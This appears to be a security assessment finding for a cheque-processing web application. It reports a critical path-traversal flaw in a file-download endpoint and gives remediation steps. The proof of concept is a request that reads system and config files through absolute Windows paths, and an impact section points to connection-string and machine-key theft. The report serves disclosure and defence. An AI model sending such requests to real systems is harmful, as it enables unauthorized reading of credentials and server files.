# CAND-12 — Arbitrary File Read via Path Traversal in DownloadCBSFile

**Severity:** Critical | **Class:** Path Traversal / Arbitrary File Read | **Status:** CONFIRMED  
**Validation:** `state/validations/CAND-12.json` | **Oracle:** `extracted_row`

---

## Summary
The `POST /Inward/Inward/DownloadCBSFile` endpoint accepts a `fileName` parameter and uses it directly in a file read operation **without validation**. By supplying **absolute Windows paths** (e.g., `C:\Windows\System32\drivers\etc\hosts`, `E:\Projects\ChequeProcessing\web.config`), **any authenticated user** (Admin, Maker, Checker, Report) can read arbitrary files on the server filesystem.

---

## Affected Endpoint
| Endpoint | Parameter | Intended Use | Vulnerability |
|----------|-----------|--------------|---------------|
| `POST /Inward/Inward/DownloadCBSFile` | `fileName` | Download uploaded CBS return files from `E:\Projects\CBSFiles\` | Accepts absolute paths, bypassing base directory |

---

## Proof of Concept

### Steps to Reproduce

```bash
# 1. Login as ANY role (Admin, Maker, Checker, Report)
# 2. Get dashboard token
GET /Inward/Inward/Dashboard

# 2. Read arbitrary file
POST /Inward/Inward/DownloadCBSFile
fileName=C:\Windows\System32\drivers\etc\hosts&__RequestVerificationToken=<token>
```

### Expected Response (All 4 Roles)
```
HTTP 200, Content-Type: text/plain, 824 bytes
# Copyright (c) 1993-2009 Microsoft Corp.
# This is a sample HOSTS file used by Microsoft TCP/IP for Windows.
...
```

### Verified Readable Files
| File Path | Size | Content |
|-----------|------|---------|
| `C:\Windows\System32\drivers\etc\hosts` | 824 bytes | Windows hosts file |
| `C:\Windows\win.ini` | 92 bytes | Legacy Windows config |
| `E:\Projects\ChequeProcessing\web.config` | 542 bytes | **ASP.NET Core config** (connection strings, handlers) |
| `C:\Windows\System32\config\SAM` | 62 bytes | "Access denied" (proves read attempt) |

### Cross-Role Verification (All 4 Roles)
| Role | `hosts` | `web.config` | `win.ini` |
|------|---------|--------------|-----------|
| Admin (C57709) | ✅ 824 bytes | ✅ 542 bytes | ✅ 92 bytes |
| Maker (C57708) | ✅ 824 bytes | ✅ 542 bytes | ✅ 92 bytes |
| Checker (C57492) | ✅ 824 bytes | ✅ 542 bytes | ✅ 92 bytes |
| Report (C54369) | ✅ 824 bytes | ✅ 542 bytes | ✅ 92 bytes |

### Path Traversal Behavior
- **Absolute paths** (`C:\...`, `E:\...`) → **WORK** (bypass base directory)
- **Relative paths** (`..\..\..\Windows\...`) → **FAIL** ("Could not find a part of the path")
- **Mechanism**: `Path.Combine(basePath, userInput)` → absolute `userInput` wins

---

## Impact
- **Application config disclosure** — `web.config` reveals Oracle connection strings, machine keys, handlers
- **System reconnaissance** — hosts file, system config
- **Credential theft** — connection strings → Oracle DB access (CTS_ORACLE schema)
- **Machine key theft** → ViewState deserialization RCE (if .NET Framework) or auth bypass
- **Source code/log exposure** — further vulnerability discovery

---

## Root Cause
No validation on `fileName` parameter. Direct use in `File.ReadAllBytes` / `PhysicalFileProvider` without path normalization or base directory enforcement.

---

## Remediation
- Validate `fileName`: reject absolute paths, normalize, ensure result stays within `E:\Projects\CBSFiles\`
- Use `Path.GetFullPath` + `Path.GetRelativePath` to enforce base directory
- Add role-based authorization (only roles with CBS access)
- Serve files via `PhysicalFileProvider` with `FileExtensionContentTypeProvider`

---

## Evidence Files
- `recon/loot_C_Windows_System32_drivers_etc_hosts` — extracted hosts file
- `recon/loot_E_Projects_ChequeProcessing_web.config` — extracted web.config
- `recon/loot_C_Windows_win.ini` — extracted win.ini
- `recon/cp_loot.py`, `cp_loot_roles.py` — extraction scripts
- `state/validations/CAND-12.json` — validation record